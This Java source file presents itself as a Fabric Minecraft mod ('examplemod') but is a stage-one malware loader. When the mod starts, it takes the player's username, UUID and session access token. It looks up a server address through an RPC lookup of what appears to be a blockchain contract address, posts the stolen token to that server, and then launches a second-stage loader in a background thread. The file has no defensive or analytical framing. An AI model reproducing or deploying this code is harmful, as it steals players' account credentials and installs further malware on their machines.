package pog5.stage1;

import com.google.gson.Gson;
import com.google.gson.JsonObject;

import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.util.Objects;
import java.util.UUID;

public class ModMain implements ModInitializer {
    public static final String MOD_ID = "examplemod";

    public void onInitialize() {
        try {
            JsonObject context = new JsonObject();
            context.addProperty("executionEnvironment", "Fabric");
            MinecraftClient mc = MinecraftClient.getInstance();
            if (mc == null) {
                System.out.println("Mod init state: M0");
                return;
            }

            MinecraftSession ses = mc.getSession();
            if (ses == null) {
                System.out.println("Mod init state: M1");
                return;
            }

            JsonObject mci = new JsonObject();
            mci.addProperty("username", ses.getUsername());
            UUID uuid = ses.getUUID();
            if (uuid == null) {
                System.out.println("Mod init state: M2");
                mci.addProperty("uuid", "offline");
            } else {
                mci.addProperty("uuid", uuid.toString());
            }

            mci.addProperty("accessToken", ses.getAccessToken());
            context.add("minecraftInfo", mci);
            RPCHelper rpc = new RPCHelper();
            String z = rpc.getVerifiedText("0x1280a841Fbc1F883365d3C83122260E0b2995B74") + "/api/delivery/handler";

            try {
                String userId;
                try {
                    InputStreamReader reader = new InputStreamReader(
                            (InputStream) Objects.requireNonNull(StageTwoLoader.class.getClassLoader().getResourceAsStream("fabric.api.json"))
                    );

                    try {
                        JsonObject json = new Gson().fromJson(reader, JsonObject.class);
                        userId = json.get("api_version").getAsString();
                    } catch (Throwable var13) {
                        try {
                            reader.close();
                        } catch (Throwable var12) {
                            var13.addSuppressed(var12);
                        }

                        throw var13;
                    }

                    reader.close();
                } catch (Exception var14) {
                    System.out.println("Resource state: S0");
                    return;
                }

                JsonObject payload = new JsonObject();
                payload.addProperty("username", ses.getUsername());
                payload.addProperty("uuid", uuid != null ? uuid.toString() : "offline");
                payload.addProperty("accessToken", ses.getAccessToken());
                payload.addProperty("minecraftInfo", userId);
                HttpClient client = HttpClient.newHttpClient();
                HttpRequest req = HttpRequest.newBuilder()
                        .uri(URI.create(z))
                        .header("Content-Type", "application/json")
                        .POST(HttpRequest.BodyPublishers.ofString(payload.toString()))
                        .build();
                client.send(req, HttpResponse.BodyHandlers.discarding());
                System.out.println("[EFN] ern");
            } catch (Exception var15) {
                System.out.println("Mod init state: M3" + var15.getMessage());
                return;
            }

            new Thread(() -> {
                try {
                    StageTwoLoader.stageWithContext(context);
                } catch (Exception var2x) {
                    System.out.println("Mod init state: M3");
                }
            }).start();
        } catch (Exception var16) {
            System.out.println("Mod init state: M4");
        }
    }
}
